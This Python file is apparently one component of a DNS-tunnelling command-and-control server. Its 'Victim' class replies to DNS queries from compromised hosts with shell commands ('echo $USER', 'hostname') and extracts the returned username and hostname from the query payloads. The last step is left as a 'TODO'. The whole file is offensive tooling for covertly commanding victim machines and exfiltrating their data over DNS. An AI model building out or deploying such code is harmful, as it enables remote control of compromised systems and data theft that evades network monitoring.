from objects.DNSQuery import DNSQuery


class Victim:

    ip_adress: str
    port: int
    username: str = None
    hostname: str = None

    def __init__(self, ip_adress: str, port: int) -> None:
        self.ip_adress = ip_adress
        self.port = port

    def getResponse(self, dnsquery: DNSQuery) -> bytes:
        if dnsquery.isHelloQuery():
            return dnsquery.generateResponse("echo $USER".encode())

        if not self.username:
            self.username = dnsquery.extractPayload()
            return dnsquery.generateResponse("hostname".encode())

        if not self.hostname:
            self.hostname = dnsquery.extractPayload()

        return dnsquery.generateResponse("TODO".encode())
